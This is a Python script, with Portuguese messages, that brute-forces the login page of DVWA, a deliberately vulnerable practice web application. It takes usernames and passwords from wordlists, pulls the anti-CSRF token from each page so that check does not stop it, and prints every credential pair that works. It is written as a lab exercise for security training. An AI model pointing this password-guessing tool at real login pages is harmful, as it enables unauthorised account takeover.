#!/usr/bin/env python3
import argparse
import sys
from html.parser import HTMLParser
from urllib.parse import urljoin

try:
    import requests
except ImportError:
    print("Dependencia ausente: instale com 'python3 -m pip install requests'", file=sys.stderr)
    raise


class LoginFormParser(HTMLParser):
    def __init__(self):
        super().__init__()
        self.user_token = None
        self.action = None

    def handle_starttag(self, tag, attrs):
        attributes = dict(attrs)
        if tag == "form":
            self.action = attributes.get("action")
        if tag == "input" and attributes.get("name") == "user_token":
            self.user_token = attributes.get("value")


def extract_login_form(html):
    parser = LoginFormParser()
    parser.feed(html)
    return parser.action, parser.user_token


def read_lines(path):
    with open(path, "r", encoding="utf-8") as source:
        return [line.strip() for line in source if line.strip()]


def run_test(base_url, users, passwords, timeout):
    session = requests.Session()
    login_url = urljoin(base_url.rstrip("/") + "/", "login.php")
    successes = []

    for username in users:
        for password in passwords:
            response = session.get(login_url, timeout=timeout)
            response.raise_for_status()
            action, token = extract_login_form(response.text)

            post_url = urljoin(login_url, action or "login.php")
            data = {
                "username": username,
                "password": password,
                "Login": "Login",
            }
            if token:
                data["user_token"] = token

            result = session.post(post_url, data=data, timeout=timeout)
            page = result.text.lower()
            success = "logout.php" in page or "you have logged in" in page
            status = "SUCESSO" if success else "FALHA"
            print(f"{status}: {username}:{password}")
            if success:
                successes.append((username, password))

    return successes


def main():
    parser = argparse.ArgumentParser(description="Teste controlado de login DVWA")
    parser.add_argument("--url", required=True, help="URL base do DVWA, por exemplo http://192.168.56.101/dvwa/")
    parser.add_argument("--users", default="wordlists/users.txt")
    parser.add_argument("--passwords", default="wordlists/passwords.txt")
    parser.add_argument("--timeout", type=float, default=5.0)
    args = parser.parse_args()

    users = read_lines(args.users)
    passwords = read_lines(args.passwords)
    if not users or not passwords:
        parser.error("As listas de usuários e senhas não podem estar vazias.")

    successes = run_test(args.url, users, passwords, args.timeout)
    print(f"\nCredenciais encontradas: {len(successes)}")
    for username, password in successes:
        print(f"- {username}:{password}")


if __name__ == "__main__":
    main()
